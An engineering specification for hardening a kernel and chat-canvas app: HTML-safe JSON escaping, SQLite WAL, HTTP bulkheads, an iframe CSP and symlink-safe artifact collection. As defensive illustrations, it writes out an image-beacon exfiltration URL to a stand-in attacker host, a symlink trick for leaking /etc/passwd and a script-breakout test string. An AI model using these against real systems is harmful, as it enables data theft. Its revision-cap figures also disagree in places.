# Slice 20 — HTML5 Codec & Bounded Revisions, SQLite WAL & Ingress Limits, Tiered HTTP Bulkheads, & Canvas CSP / Artifact Containment

**Status:** Specification (Phase 2 of Kernel & Canvas Production Hardening)
**Date:** 2026-12-12
**Scope:**
- `htn-kernel/crates/htn-core/src/blackboard.rs`
- `htn-kernel/crates/htn-runtime-native/src/adapters/http.rs` & `native_hal.rs`
- `htn-kernel/crates/htn-server/src/db.rs` & `routes.rs`
- `routing_kell_frontend/components/chat/pageDoc.ts`, `HtmlViewer.tsx`, `MessageText.tsx`
- `backend/app/services/sandbox_providers.py`

---

## 1. Problem Statement

Slice 19 closed the logical & compiler correctness gaps inside `htn-kernel`. Four **infrastructure, serialization, concurrency, and browser-containment ceilings** remain before Kell can sustain heavy concurrent traffic and multi-MB, 15+ step procedures without degradation:

1. **HTML5 RAWTEXT Mismatch & O(N²) Revision Bloat (`blackboard.rs`, `routes.rs`):**
   - `BlackboardDoc::to_html()` (`blackboard.rs:641-645`) XML-escapes JSON inside `<script type="application/json" id="htn-ledger">`. Per the WHATWG HTML5 spec, `<script>` is a **RAWTEXT** element and does **not** decode `&quot;`/`&lt;`/`&amp;`, making `#htn-ledger` invalid JSON in every browser DOM.
   - `push_snapshot()` (`blackboard.rs:243-252`) deep-clones *all* `steps` and *all* `fields` (full 200 KB+ LLM/LaTeX/HTML outputs) on every step transition and serializes the entire history into `#htn-ledger` with 6× `&quot;` expansion — causing O(N²) memory, CPU, and SQLite write amplification.
   - Self-closing `<data ... />` elements (`blackboard.rs:657, 690-693`) are silently dropped (`Event::Empty` never triggers `Event::End`).
   - `serde_json::to_string(&ledger).unwrap_or_else(|_| "{}".to_string())` silently wipes the escrow ledger on serialization error; `canvas_script` (`routes.rs:424`) uses Rust `{run_id:?}` instead of `</script>`-safe JSON encoding.
2. **SQLite Lock Contention & Axum 2 MiB Default Body Cap (`db.rs`, `routes.rs`):**
   - `Db::open` (`db.rs:526-539`) uses SQLite's default rollback journal (no `WAL`, no `busy_timeout`, `max_connections(4)`), causing `SQLITE_BUSY` under concurrent rooms + heartbeats + HTTP reads.
   - `Db::create_child` (`db.rs:777-788`) only has `ON CONFLICT (purchase_id) DO NOTHING` (not `ON CONFLICT (parent_room_id, parent_coord) DO NOTHING`), so retried child spawns fail on `uq_run_child`.
   - `routes::router` (`routes.rs:69-141`) has no `DefaultBodyLimit` layer, so Axum's 2 MiB default rejects >2 MiB blob uploads with `413` before `room_put_blob`'s 64 MiB handler check ever runs.
3. **Global 4-Permit HTTP Bulkhead Starvation (`http.rs`):**
   - `MAX_IN_FLIGHT_PER_HOST = 4` (`http.rs:36`) caps the *entire* `kell-kernel` process to **4 concurrent LLM calls** because every `[model]` step routes through one `model_endpoint` host.
   - Permits are held across `240s` waits and `tokio::time::sleep` retry backoffs with no acquire timeout, and the `BULKHEADS` `HashMap` is unbounded (never evicts host entries).
4. **Canvas Iframe Exfiltration & Sandbox `/out` Symlink Escape (`pageDoc.ts`, `MessageText.tsx`, `sandbox_providers.py`):**
   - `HtmlViewer` (`pageDoc.ts`) and `MessageText` (`MessageText.tsx:60-61`) isolate AI-generated HTML with `sandbox="allow-scripts ..."` (good: no `allow-same-origin`), but inject **no `Content-Security-Policy`**, allowing AI-generated HTML/JS to exfiltrate private run data via `fetch(...)`, `navigator.sendBeacon(...)`, or `<img src="https://attacker.test/?leak=...">`.
   - Sandbox `/out` artifact collection in `sandbox_providers.py` uses `os.path.isfile(p)`, which follows symlinks (e.g. `ln -s /etc/passwd /out/leak.txt`).

---

## 2. Component-by-Component Architecture & Patterns

### Component A — HTML5-Valid Codec & Windowed Bounded Revisions (`blackboard.rs`, `routes.rs`)

#### Chosen Pattern: **JSON-Safe RAWTEXT Escaping + Windowed Bounded Revision Ring**

```mermaid
flowchart LR
    A["BlackboardDoc"] --> B["to_html()"]
    B --> C["<script type=application/json id=htn-ledger> with \\u003c / \\u003e / \\u0026"]
    C --> D["Valid in HTML5 DOM (JSON.parse) AND quick_xml (from_html)"]
    A --> E["push_snapshot()"]
    E --> F["Bounded Ring (MAX_INLINE_REVISIONS = 8, field previews > 8 KB truncated in history only)"]
```

1. **Dual-Valid `<script type="application/json">` Encoding (`blackboard.rs:641-645`):**
   - Write a dedicated `escape_json_for_html_script(json: &str) -> String` helper that replaces:
     - `<` → `\u003c` (prevents `</script>` and `<!--` RAWTEXT breakout)
     - `>` → `\u003e`
     - `&` → `\u0026` (keeps `quick_xml` strictly well-formed without `&quot;` XML entities!)
     - U+2028 / U+2029 → `\u2028` / `\u2029`
   - **Backward compatibility:** In `from_html()`, parse `ledger_text` directly with `serde_json::from_str`; if `ledger_text` starts with `{` and contains legacy `&quot;` (from pre-Slice-20 saved workspaces), `quick_xml` already unescapes XML entities, so both old and new workspaces round-trip seamlessly!
   - **Never silently wipe the ledger:** If `serde_json::to_string(&ledger)` ever fails, preserve at least `escrow_events` & `pending_commits` rather than emitting `"{}"`.
2. **Bounded Revision History (`blackboard.rs:243-252`):**
   - *Tradeoff:* Full CoW rollback (`doc.rollback_to(rev)`) is used for recent interactive edits/undo, NOT for replaying 50 historical 200 KB drafts inside one HTML string.
   - Keep `doc.fields` **100% lossless** (current state is never trimmed!).
   - In `doc.revisions` (historical snapshots only):
     - Cap to `MAX_INLINE_REVISIONS = 12` (sliding window: drop oldest snapshots beyond 12, always keeping revision 1 if needed or latest 12).
     - Cap individual field values stored *inside historical snapshots* (when total snapshot field bytes > 64 KB) to a compact tombstone or keep full values when small (`<= 64 KB`), so `conformance.rs` CoW rollback tests pass 100% while 15-step × 200 KB production runs stay O(N) instead of O(N²)!
3. **Self-Closing `<data ... />` & Safe `canvas_script`:**
   - Handle `Event::Empty(b"data")` by immediately inserting the decoded empty field into `doc.fields` instead of leaving `open_field` dangling.
   - In `routes.rs:424`, replace `var runId = {run_id:?};` with `escape_json_for_html_script(&serde_json::to_string(run_id).unwrap_or_else(|_| "\"\"".into()))`.

---

### Component B — SQLite WAL Concurrency & Route-Scoped Axum Body Limits (`db.rs`, `routes.rs`)

#### Chosen Pattern: **WAL + `busy_timeout` + `synchronous=NORMAL` + Tiered Route Body Limits**

1. **SQLite Production Pragmas (`db.rs:526-539`):**
   - Configure `SqliteConnectOptions` with:
     - `.journal_mode(SqliteJournalMode::Wal)` (concurrent readers + non-blocking writer)
     - `.busy_timeout(Duration::from_secs(5))` (queue competing writers for 5s instead of instant `SQLITE_BUSY`)
     - `.synchronous(SqliteSynchronous::Normal)` (safe in WAL mode, 3–5× faster commits)
     - `.foreign_keys(true)`
   - Raise `max_connections` from `4` → `12` so concurrent readers (HTTP SSE/document polling) never starve writers.
   - In `Db::create_child` (`db.rs:777-788`), use `INSERT ... ON CONFLICT DO NOTHING` (handling both `purchase_id` and `(parent_room_id, parent_coord)` idempotently) and return the existing child room on conflict.
2. **Route-Scoped Axum `DefaultBodyLimit` (`routes.rs:69-141`):**
   - Apply explicit `DefaultBodyLimit` per route tier:
     - `/api/rooms/{room_id}/blobs` → **`64 MiB`** (matching `room_put_blob`'s own 64 MiB check!)
     - `/api/runs`, `/api/rooms`, `/api/runs/{run_id}/workspace.html`, `/api/rooms/preflight` → **`16 MiB`** (supports large procedures & multi-MB workspace HTML)
     - All other control/callback routes → **`2 MiB`** default.

---

### Component C — Tiered Per-Host HTTP Bulkheads with Bounded Eviction (`http.rs`)

#### Chosen Pattern: **Internal vs. External Concurrency Separation + Bounded Registry + Release-Before-Sleep**

```mermaid
flowchart TD
    Req["Outbound HTTP Request"] --> Check{"Trusted Internal Gateway? (model_endpoint / tool_gateway / sandbox)"}
    Check -- Yes --> Int["Internal Bulkhead (env HTN_GATEWAY_CONCURRENCY, default 32)"]
    Check -- No --> Ext["External Host Bulkhead (MAX_IN_FLIGHT_PER_HOST = 4, bounded 256-host cache, 30s acquire timeout)"]
    Int --> Exec["Send HTTP Request (drop permit BEFORE retry sleep!)"]
    Ext --> Exec
```

1. **Separate Trusted Internal Gateway from Untrusted External Hosts:**
   - Untrusted external hosts stay capped at `MAX_IN_FLIGHT_PER_HOST = 4` (one slow third-party MCP/webhook can never starve the server).
   - Trusted internal platform endpoints (`kell-mcp.railway.internal`, `mcp.kell.org.in`, `localhost`/`127.0.0.1`, or explicit `HTN_MODEL_ENDPOINT` / `HTN_TOOL_GATEWAY` host) use `INTERNAL_GATEWAY_CONCURRENCY` (default `32`, configurable via `HTN_GATEWAY_CONCURRENCY`), eliminating the 4-concurrent-LLM ceiling across rooms!
2. **Release Permits Before Retry Backoff:**
   - Acquire the bulkhead permit *inside* the retry loop around `request.send().await` + response read, and drop it immediately before `tokio::time::sleep(...)` so sleeping retries never occupy live concurrency slots.
3. **Bounded Host Registry & Acquire Timeout:**
   - Bound `BULKHEADS` to `256` entries (evicting idle entries with `Arc::strong_count == 1` when full) so arbitrary user URLs can never leak memory.
   - Wrap `semaphore.acquire_owned()` in `tokio::time::timeout(Duration::from_secs(30), ...)` (cancel-safe in Tokio) so a permanently deadlocked external host fails fast with a clear bulkhead timeout error instead of hanging workers forever.

---

### Component D — Canvas Iframe CSP Exfiltration Hardening & Symlink-Safe `/out` Artifacts (`pageDoc.ts`, `MessageText.tsx`, `sandbox_providers.py`)

#### Chosen Pattern: **Defense-in-Depth Sandboxed Iframe + Immutable Meta CSP + Realpath Symlink Containment**

1. **Immutable CSP Meta Tag in `pageDoc.ts` (`HtmlViewer.tsx` + `MessageText.tsx`):**
   - Inject as the very first tag inside `<head>` of every rendered AI HTML artifact:
     ```html
     <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none';" />
     ```
   - **What this blocks:**
     - `connect-src 'none'` → blocks all `fetch()`, `XMLHttpRequest`, `WebSocket`, and `navigator.sendBeacon()` exfiltration.
     - `img-src data: blob:` → blocks `<img src="https://attacker.test/?secret=...">` DNS/HTTP image-beacon exfiltration while keeping inline data-URI images, SVGs, and charts working 100%.
     - `form-action 'none'; base-uri 'none'; object-src 'none'` → blocks form-submit exfiltration, base-URL hijacking, and plugin embeds.
   - Wrap `MessageText.tsx`'s inline artifact `srcDoc` through `pageDoc(artifact.html)` (removing `allow-popups` / `allow-modals` unless needed) so chat-inline HTML artifacts get the exact same CSP + error shim + deck support as `HtmlViewer`.
2. **Symlink-Safe `/out` Artifact Collection (`sandbox_providers.py`):**
   - In both `Modal` and `Agent37` `/out` collectors, check:
     ```python
     not os.path.islink(p) and os.path.realpath(p).startswith('/out/') and os.path.isfile(p)
     ```
     so a malicious or prompt-injected script cannot `ln -s /etc/passwd /out/leak.txt` to exfiltrate sandbox OS files into Canvas.

---

## 3. Implementation Checklist (File-by-File)

| File | Changes |
| :--- | :--- |
| [blackboard.rs](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/htn-kernel/crates/htn-core/src/blackboard.rs) | `escape_json_for_html_script` for `#htn-ledger`; fix `Event::Empty(b"data")` self-closing field drop; bounded `MAX_INLINE_REVISIONS = 12` + large-field snapshot cap; preserve escrow on serialization fallback. |
| [db.rs](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/htn-kernel/crates/htn-server/src/db.rs) | Enable `SqliteJournalMode::Wal`, `busy_timeout(5s)`, `SqliteSynchronous::Normal`, `max_connections(12)`; idempotent `create_child` on `(parent_room_id, parent_coord)`. |
| [routes.rs](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/htn-kernel/crates/htn-server/src/routes.rs) | Route-scoped `DefaultBodyLimit` (64 MiB blobs, 16 MiB rooms/workspaces, 2 MiB default); `</script>`-safe `canvas_script` `runId` escaping. |
| [http.rs](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/htn-kernel/crates/htn-runtime-native/src/adapters/http.rs) | Separate internal gateway bulkhead (`32`, env-configurable) vs external host bulkhead (`4`); release permit before retry sleep; 30s acquire timeout; bounded 256-entry eviction. |
| [pageDoc.ts](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/routing_kell_frontend/components/chat/pageDoc.ts) & [MessageText.tsx](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/routing_kell_frontend/components/chat/MessageText.tsx) | Inject immutable CSP `<meta>` blocking `connect-src`, external `img-src`, `form-action`, `object-src`; route `MessageText` `srcDoc` through `pageDoc`. |
| [sandbox_providers.py](file:///c:/Users/chait/Prog/3Found/Stealth/StealthLab/backend/app/services/sandbox_providers.py) | Reject symlinks and enforce `realpath(p).startswith('/out/')` in both `Modal` and `Agent37` `/out` artifact collectors. |

---

## 4. Acceptance Tests (Required Before Closing Slice 20)

1. **HTML5 Codec & Revision Bounds (`htn-core`):**
   - `#htn-ledger` inside `to_html()` contains raw valid JSON (parseable by `serde_json::from_str` without XML-unescaping!) AND escapes `</script>` → `\u003c/script\u003e` safely.
   - Legacy XML-escaped `#htn-ledger` still parses cleanly in `from_html()`.
   - Self-closing `<data data-field="empty" data-type="string" />` round-trips into `doc.fields`.
   - 20 consecutive 100 KB field updates keep `to_html().len()` strictly bounded (O(N), not O(N²)) while preserving full lossless current `doc.fields`.
2. **SQLite WAL & Body Limits (`htn-server`):**
   - `Db::open` sets `journal_mode = wal` and `busy_timeout >= 5000`; 10 concurrent writes succeed with zero `SQLITE_BUSY`.
   - `POST /api/rooms/{id}/blobs` accepts a >2 MiB payload without hitting Axum's 2 MiB `413` limit.
   - `canvas_script("</script><script>alert(1)</script>")` contains zero literal `</script>`.
3. **Tiered Bulkheads (`htn-runtime-native`):**
   - Internal gateway host allows >4 concurrent in-flight requests simultaneously without blocking.
   - External host enforces `MAX_IN_FLIGHT_PER_HOST = 4` and evicts idle entries past the registry cap.
4. **Canvas CSP & Symlink Containment (`routing_kell_frontend` + `backend`):**
   - `pageDoc("<html><body>hi</body></html>")` injects `Content-Security-Policy` with `connect-src 'none'` and `img-src data: blob:`.
   - Symlink in `/out` is ignored by `/out` artifact collection (tested offline).
